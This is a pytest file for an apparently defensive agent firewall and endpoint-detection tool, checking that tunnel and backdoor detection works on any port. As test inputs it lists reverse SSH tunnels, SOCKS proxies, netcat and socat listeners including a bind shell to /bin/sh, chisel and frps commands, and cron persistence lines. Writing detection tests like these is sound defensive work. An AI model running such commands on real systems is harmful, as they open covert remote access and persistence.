"""Tunnel detection must be port-agnostic.

2207/2208 were the ports of ONE historical incident. These tests use arbitrary ports to prove
the firewall, Blue-Team socket patrol, Host EDR and persistence hunter do not depend on them.
"""

from __future__ import annotations

import pytest

from aegis import hostos
from aegis.blue_team import PERSISTENCE_BACKDOOR_RE, BlueTeamPatrol
from aegis.engine import AegisEngine
from aegis.host_edr import HostEDRSentinel
from aegis.hostos.base import HostOS, TcpConn
from aegis.models import ToolCallRequest
from aegis.tunnel_sockets import classify_connections


def _rules(eng: AegisEngine, cmd: str, session: str):
    res = eng.inspect_tool_call(ToolCallRequest(session_id=session, tool_name="run_command",
                                                arguments={"command": cmd}))
    return res, [f.rule_id for f in res.findings]


@pytest.mark.parametrize("cmd", [
    "ssh -p 8443 op@203.0.113.7",
    "ssh -p 80 op@203.0.113.7",
    "ssh -o Port=53 op@203.0.113.7",
    "autossh -M 0 -N -R 39182:127.0.0.1:22 u@203.0.113.7",
    "ssh -N -L 47011:10.0.0.9:3389 jump.example",
    "ssh -D 61080 -N op@203.0.113.7",
    "socat TCP-LISTEN:54321,fork TCP:10.0.0.5:22",
    "socat OPENSSL-LISTEN:10443,fork,verify=0 TCP:127.0.0.1:22",
    "nc -lvp 31337",
    "ncat --listen 50001 -k",
    "chisel client 198.51.100.4:7000 R:socks",
    "frps -c frps.ini",
])
def test_firewall_flags_tunnels_on_arbitrary_ports(cmd):
    eng = AegisEngine(db_path=":memory:")
    eng.policy_manager.config.restricted_tunnel_ports = []  # no IOC watchlist at all
    res, rules = _rules(eng, cmd, "s-any-port")
    assert "SHELL-008" in rules, (cmd, rules)
    assert res.verdict.value == "BLOCK"


@pytest.mark.parametrize("cmd", [
    "ssh -p 2222 deploy@build01.corp.example uptime",
    "ssh -l deploy build01.corp.example uptime",
    "ssh -i deploy_key -o StrictHostKeyChecking=no ci@build01.corp.example make test",
    "nc -zv build01.corp.example 22",
])
def test_firewall_benign_ssh_and_nc_not_tunnel(cmd):
    eng = AegisEngine(db_path=":memory:")
    _, rules = _rules(eng, cmd, f"s-benign-{abs(hash(cmd))}")
    assert "SHELL-008" not in rules, (cmd, rules)


class _FakeHost(HostOS):
    name = "fake"

    def __init__(self, conns):
        self._conns = conns

    def tcp_connections(self, pid=None, established_only=False):
        return list(self._conns)


CONNS = [
    TcpConn(101, "autossh", ("0.0.0.0", 39182), None, "LISTEN"),
    TcpConn(102, "socat", ("0.0.0.0", 49211), None, "LISTEN"),
    TcpConn(103, "ssh", ("10.0.0.5", 51000), ("203.0.113.7", 8443), "ESTABLISHED"),
    TcpConn(104, "ssh", ("10.0.0.5", 51001), ("203.0.113.8", 2222), "ESTABLISHED"),
    TcpConn(105, "ssh", ("127.0.0.1", 15432), None, "LISTEN"),
    TcpConn(106, "sshd", ("0.0.0.0", 2200), None, "LISTEN"),
    # benign
    TcpConn(201, "ssh", ("10.0.0.5", 51002), ("10.20.0.5", 22), "ESTABLISHED"),
    TcpConn(202, "sshd", ("0.0.0.0", 22), None, "LISTEN"),
    TcpConn(203, "python3", ("127.0.0.1", 8765), None, "LISTEN"),
    TcpConn(204, "Google Chrome", ("10.0.0.5", 51003), ("142.250.1.1", 443), "ESTABLISHED"),
]


def test_classifier_any_port_without_watchlist():
    hits = classify_connections(CONNS, restricted_ports=[], allowed_ssh_ports=[22])
    by_pid = {}
    for h in hits:
        by_pid.setdefault(h["pid"], []).append(h)
    assert {201, 202, 203, 204}.isdisjoint(by_pid)
    assert by_pid[102][0]["rule_id"] == "BT-NET-03" and by_pid[102][0]["indicator"] == "tcp:49211"
    assert any(h["rule_id"] == "BT-NET-04" for h in by_pid[101])  # ssh-family forward listener
    ssh_8443 = by_pid[103][0]
    assert ssh_8443["rule_id"] == "BT-NET-02" and ssh_8443["severity"] == "critical"
    ssh_2222 = by_pid[104][0]
    assert ssh_2222["rule_id"] == "BT-NET-02" and ssh_2222["severity"] == "high"
    assert by_pid[105][0]["rule_id"] == "BT-NET-04"
    assert by_pid[106][0]["rule_id"] == "BT-NET-04"
    # allowlisting a custom SSH port silences it
    assert not [h for h in classify_connections(CONNS, [], [22, 2222]) if h["pid"] == 104]


def test_ioc_watchlist_is_only_a_supplement():
    conns = [TcpConn(301, "python3", ("0.0.0.0", 4444), None, "LISTEN"),
             TcpConn(302, "curl", ("10.0.0.5", 51010), ("198.51.100.9", 4444), "ESTABLISHED")]
    assert classify_connections(conns, restricted_ports=[]) == []
    hits = classify_connections(conns, restricted_ports=[4444])
    assert {h["pid"] for h in hits} == {301, 302} and all(h["rule_id"] == "BT-NET-01" for h in hits)


def test_blue_team_patrol_and_edr_use_port_agnostic_sockets():
    hostos.reset(_FakeHost(CONNS))
    try:
        eng = AegisEngine(db_path=":memory:")
        eng.policy_manager.config.restricted_tunnel_ports = []
        edr = HostEDRSentinel(eng)
        hits, n = BlueTeamPatrol(eng, edr)._patrol_network_sockets()
        assert n == len(CONNS)
        assert {"tcp:49211"} <= {h["indicator"] for h in hits}
        status = edr.scan_once()
        assert {s["pid"] for s in status["tunnel_sockets"]} >= {101, 102, 103}
    finally:
        hostos.reset()


@pytest.mark.parametrize("line,hit", [
    ("*/5 * * * * autossh -N -R 40001:localhost:22 x@203.0.113.7", True),
    ("@reboot ssh -fN -R 18822:127.0.0.1:22 x@203.0.113.7", True),
    ("@reboot socat TCP-LISTEN:61234,fork EXEC:/bin/sh", True),
    ("@reboot nc -l 9999", True),
    ("alias ll='ls -l'", False),
    ("alias prod='ssh -l deploy prod.example'", False),
    ("export PORT=2207", False),  # a bare number is not a backdoor
])
def test_persistence_regex_is_construct_based(line, hit):
    assert bool(PERSISTENCE_BACKDOOR_RE.search(line)) is hit
